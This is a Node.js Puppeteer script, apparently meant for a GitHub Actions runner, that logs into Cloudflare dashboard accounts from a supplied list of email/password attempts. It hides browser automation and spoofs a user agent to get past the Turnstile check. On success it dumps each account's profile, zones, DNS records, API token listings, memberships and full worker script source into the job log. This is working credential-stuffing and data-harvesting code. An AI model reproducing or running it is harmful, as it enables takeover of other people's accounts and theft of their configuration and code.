// Cloudflare dashboard login + read-only zone dump (runs on GitHub Actions runner with /usr/bin/google-chrome)
// env: CF_ATTEMPTS = JSON [{email, pass, tag}]  HEADFUL=1 optional  DUMP_ONLY_COOKIE optional
const puppeteer = require('puppeteer-core');
const fs = require('fs');

const ATTEMPTS = JSON.parse(process.env.CF_ATTEMPTS || '[]');
const HEADFUL = process.env.HEADFUL === '1';
const CHROME = process.env.CHROME_PATH || '/usr/bin/google-chrome';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function log(...a) { console.log(...a); }

async function fetchJson(page, path, maxLen = 100000) {
  return await page.evaluate(async (p) => {
    try {
      const r = await fetch(p, { credentials: 'include', headers: { 'Accept': 'application/json' } });
      const t = await r.text();
      return { status: r.status, body: t.slice(0, 120000) };
    } catch (e) { return { status: 0, body: 'ERR ' + e.message }; }
  }, path).catch((e) => ({ status: 0, body: 'EVAL_ERR ' + e.message }));
}

async function fetchText(page, path) {
  return await page.evaluate(async (p) => {
    try {
      const r = await fetch(p, { credentials: 'include' });
      const t = await r.text();
      return { status: r.status, body: t.slice(0, 60000) };
    } catch (e) { return { status: 0, body: 'ERR ' + e.message }; }
  }, path).catch((e) => ({ status: 0, body: 'EVAL_ERR ' + e.message }));
}

async function dumpAll(page, tag) {
  const R = {};
  R.user = await fetchJson(page, '/api/v4/user');
  R.zones = await fetchJson(page, '/api/v4/zones?per_page=100&page=1');
  R.accounts = await fetchJson(page, '/api/v4/accounts?per_page=50');
  R.tokens = await fetchJson(page, '/api/v4/user/tokens?per_page=50');
  R.memberships = await fetchJson(page, '/memberships');
  log('CFRESULT::' + tag + '::user ' + (R.user.body || '').slice(0, 5000));
  log('CFRESULT::' + tag + '::zones ' + (R.zones.body || '').slice(0, 30000));
  log('CFRESULT::' + tag + '::accounts ' + (R.accounts.body || '').slice(0, 8000));
  log('CFRESULT::' + tag + '::tokens ' + (R.tokens.body || '').slice(0, 8000));
  log('CFRESULT::' + tag + '::memberships ' + (R.memberships.body || '').slice(0, 8000));

  let zj = null, aj = null;
  try { zj = JSON.parse(R.zones.body); } catch (e) {}
  try { aj = JSON.parse(R.accounts.body); } catch (e) {}
  const zones = (zj && zj.result) || [];
  const accounts = (aj && aj.result) || [];
  const seenScripts = new Set();
  for (const z of zones) {
    const zd = { id: z.id, name: z.name, status: z.status, plan: z.plan && z.plan.name };
    log('CFRESULT::' + tag + '::zone ' + z.name + ' ' + JSON.stringify(zd));
    const dns = await fetchJson(page, `/api/v4/zones/${z.id}/dns_records?per_page=500`);
    log('CFRESULT::' + tag + '::dns::' + z.name + ' ' + (dns.body || '').slice(0, 120000));
    const ssl = await fetchJson(page, `/api/v4/zones/${z.id}/settings/ssl`);
    log('CFRESULT::' + tag + '::ssl::' + z.name + ' s=' + ssl.status + ' ' + (ssl.body || '').slice(0, 2000));
    const ws = await fetchJson(page, `/api/v4/zones/${z.id}/workers/scripts`);
    log('CFRESULT::' + tag + '::wscripts::' + z.name + ' ' + (ws.body || '').slice(0, 30000));
    const wr = await fetchJson(page, `/api/v4/zones/${z.id}/workers/routes`);
    log('CFRESULT::' + tag + '::wroutes::' + z.name + ' ' + (wr.body || '').slice(0, 30000));
    let sj = null; try { sj = JSON.parse(ws.body); } catch (e) {}
    for (const sc of ((sj && sj.result) || [])) {
      const key = z.id + '/' + sc.id;
      if (seenScripts.has(key)) continue;
      seenScripts.add(key);
      const c = await fetchText(page, `/api/v4/zones/${z.id}/workers/scripts/${encodeURIComponent(sc.id)}/content`);
      log('CFRESULT::' + tag + '::wcontent::' + z.name + '::' + sc.id + ' s=' + c.status + ' len=' + (c.body || '').length + '\n' + (c.body || '').slice(0, 20000));
    }
  }
  for (const a of accounts) {
    for (const ep of [`/api/v4/accounts/${a.id}/workers/scripts`, `/api/v4/accounts/${a.id}/workers/subdomain`]) {
      const r = await fetchJson(page, ep);
      log('CFRESULT::' + tag + '::acct::' + a.id + ' ' + ep + ' s=' + r.status + ' ' + (r.body || '').slice(0, 12000));
    }
  }
  const zr = await fetchJson(page, '/api/v4/zones?per_page=1&page=1');
  log('CFRESULT::' + tag + '::zoneresult_summary ' + (zr.body || '').slice(0, 600));
}

async function oneAttempt(browser, a) {
  const tag = a.tag || (a.email + '#' + (a.i || 0));
  const email = a.email, pass = a.pass;
  log('\n===== ATTEMPT ' + tag + ' email=' + email + ' passlen=' + (pass || '').length);
  const newCtx = browser.createBrowserContext ? browser.createBrowserContext.bind(browser) : browser.createIncognitoBrowserContext.bind(browser);
  const ctx = await newCtx();
  const page = await ctx.newPage();
  await page.setViewport({ width: 1366, height: 900 });
  await page.setUserAgent('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36');
  await page.setExtraHTTPHeaders({ 'Accept-Language': 'en-US,en;q=0.9' });
  const resp = [];
  const ts = [];
  page.on('response', async (r) => {
    const u = r.url();
    try {
      if (/dash\.cloudflare\.com\/api\/v4\//.test(u)) {
        let b = '';
        try { b = (await r.text()).slice(0, 2000); } catch (e) {}
        resp.push({ s: r.status(), u: u.slice(0, 220), b: b.replace(/\s+/g, ' ') });
      } else if (/challenges\.cloudflare\.com|cdn-cgi\/challenge/.test(u)) {
        ts.push(r.status() + ' ' + u.slice(0, 200));
      }
    } catch (e) {}
  });
  page.on('requestfailed', (r) => { const u = r.url(); if (/challenges\.cloudflare|turnstile/.test(u)) ts.push('FAIL ' + r.failure() && r.failure().errorText + ' ' + u.slice(0, 160)); });

  let ok = false;
  for (let i = 0; i < 4 && !ok; i++) {
    try { await page.goto('https://dash.cloudflare.com/login', { waitUntil: 'domcontentloaded', timeout: 60000 }); ok = true; }
    catch (e) { log('GOTO_RETRY ' + i + ' ' + String(e.message).split('\n')[0]); await sleep(2500); }
  }
  if (!ok) { log('GOTO_FAILED'); await ctx.close(); return false; }
  await sleep(4500);
  await page.evaluate(() => { const b = document.querySelector('#onetrust-accept-btn-handler'); if (b) b.click(); const sdk = document.querySelector('#onetrust-consent-sdk'); if (sdk) sdk.remove(); }).catch(() => {});
  await sleep(600);
  // wait for form
  try { await page.waitForSelector('#email', { timeout: 25000 }); } catch (e) { log('NO_EMAIL_FIELD'); }
  await page.click('#email', { clickCount: 3 }).catch(() => {});
  await page.type('#email', email, { delay: 35 }).catch(async () => { await page.focus('#email').catch(() => {}); await page.keyboard.type(email, { delay: 35 }); });
  await sleep(300);
  await page.click('#password').catch(() => {});
  await page.type('#password', pass, { delay: 35 }).catch(async () => { await page.focus('#password').catch(() => {}); await page.keyboard.type(pass, { delay: 35 }); });
  await sleep(400);
  // wait for turnstile token in hidden input cf_challenge_response (also check security_token changes)
  let tok = '';
  let tsInfo = '';
  for (let i = 0; i < 45; i++) {
    await sleep(1000);
    const st = await page.evaluate(() => {
      const e = document.querySelector('input[name=cf_challenge_response]');
      const s = document.querySelector('input[name=security_token]');
      const txt = document.body ? document.body.innerText : '';
      const m = txt.match(/(Error[^\n]{0,30}60\d{4}|600010|problem with verification|captcha[^\n]{0,40})/i);
      return { tok: e ? e.value : '', sec: s ? s.value.slice(0, 24) : '', err: m ? m[0] : '' };
    }).catch(() => ({ tok: '', sec: '', err: '' }));
    tok = st.tok; tsInfo = JSON.stringify(st);
    if (tok) break;
    if (i === 44) log('TS_TIMEOUT ' + tsInfo);
  }
  log('TS ' + tag + ' toklen=' + tok.length + ' ' + tsInfo);
  if (!tok) {
    // one reload retry
    log('TS_EMPTY_RETRY');
    try {
      await page.reload({ waitUntil: 'domcontentloaded', timeout: 60000 });
      await sleep(4000);
      await page.evaluate(() => { const b = document.querySelector('#onetrust-accept-btn-handler'); if (b) b.click(); const sdk = document.querySelector('#onetrust-consent-sdk'); if (sdk) sdk.remove(); }).catch(() => {});
      await page.click('#email', { clickCount: 3 }).catch(() => {});
      await page.type('#email', email, { delay: 30 }).catch(() => {});
      await page.click('#password').catch(() => {});
      await page.type('#password', pass, { delay: 30 }).catch(() => {});
      for (let i = 0; i < 35; i++) {
        await sleep(1000);
        tok = await page.evaluate(() => { const e = document.querySelector('input[name=cf_challenge_response]'); return e ? e.value : ''; }).catch(() => '');
        if (tok) break;
      }
      log('TS2 ' + tag + ' toklen=' + tok.length);
    } catch (e) { log('RELOAD_ERR ' + e.message.slice(0, 200)); }
  }
  // submit
  const nRespBefore = resp.length;
  const clicked = await page.evaluate(() => {
    const bs = [...document.querySelectorAll('button')];
    const b = bs.find((x) => /^\s*(sign in|log in|login)\s*$/i.test((x.innerText || '').trim()) && !x.disabled);
    if (b) { b.click(); return 'click:' + (b.innerText || '').trim(); }
    const f = document.querySelector('form');
    if (f) { try { f.requestSubmit(); } catch (e) { f.submit(); } return 'formsubmit'; }
    return 'none';
  }).catch((e) => 'EVALERR ' + e.message);
  log('SUBMIT ' + clicked);
  // wait for login outcome
  let done = false;
  for (let i = 0; i < 30 && !done; i++) {
    await sleep(1000);
    const st = await page.evaluate(() => ({ url: location.href, title: document.title, text: (document.body ? document.body.innerText : '').slice(0, 200) })).catch(() => ({ url: '', title: '', text: '' }));
    if (!/\/login(\?|$)/.test(st.url)) done = true;
    if (resp.slice(nRespBefore).some((x) => /\/api\/v4\/login/.test(x.u))) done = true;
  }
  await sleep(3500);
  const url = await page.url();
  const title = await page.title().catch(() => '');
  const text = await page.evaluate(() => (document.body ? document.body.innerText : '').slice(0, 1800)).catch(() => '');
  const cookies = await page.cookies().catch(() => []);
  log('AFTER ' + tag + ' URL=' + url + ' TITLE=' + title.replace(/\n/g, ' '));
  log('TEXT ' + tag + ' ' + JSON.stringify(text.slice(0, 1200)));
  log('COOKIES ' + tag + ' ' + cookies.map((c) => c.name + '@' + c.domain + (c.secure ? 's' : '')).join(','));
  if (ts.length) log('TSNET ' + tag + ' ' + ts.slice(-6).join(' | '));
  for (const x of resp.slice(-14)) log('API ' + tag + ' ' + x.s + ' ' + x.u + ' :: ' + x.b.slice(0, 700));

  const loginResp = resp.slice(nRespBefore).find((x) => /\/api\/v4\/login/.test(x.u));
  let success = false;
  if (loginResp && loginResp.s === 200 && /"success":true/.test(loginResp.b)) success = true;
  if (!/dash\.cloudflare\.com\/login/.test(url) && !/dash\.cloudflare\.com\/?$/.test(url)) success = true;
  if (/dash\.cloudflare\.com\/?(\?[^#]*)?$/.test(url) && cookies.some((c) => /session|dash/i.test(c.name))) success = true;

  if (success) {
    log('LOGIN_OK ' + tag + ' url=' + url);
    await dumpAll(page, tag);
  } else {
    // even if uncertain, check /api/v4/user to see whether cookie session exists
    const u = await fetchJson(page, '/api/v4/user');
    log('USER_PROBE ' + tag + ' s=' + u.status + ' ' + (u.body || '').slice(0, 500));
    if (u.status === 200 && /"success":true/.test(u.body || '')) {
      log('LOGIN_OK_VIA_USER ' + tag);
      await dumpAll(page, tag);
      success = true;
    }
  }
  try { await ctx.close(); } catch (e) {}
  return success;
}

(async () => {
  const browser = await puppeteer.launch({
    executablePath: CHROME,
    headless: HEADFUL ? false : 'new',
    args: ['--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage', '--disable-gpu', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--lang=en-US'],
  });
  log('BROWSER ' + await browser.version());
  try {
    for (const a of ATTEMPTS) {
      try { await oneAttempt(browser, a); } catch (e) { log('ATTEMPT_ERR ' + (a.tag || a.email) + ' ' + e.message); }
    }
  } finally {
    await browser.close().catch(() => {});
  }
  log('DONE');
})();
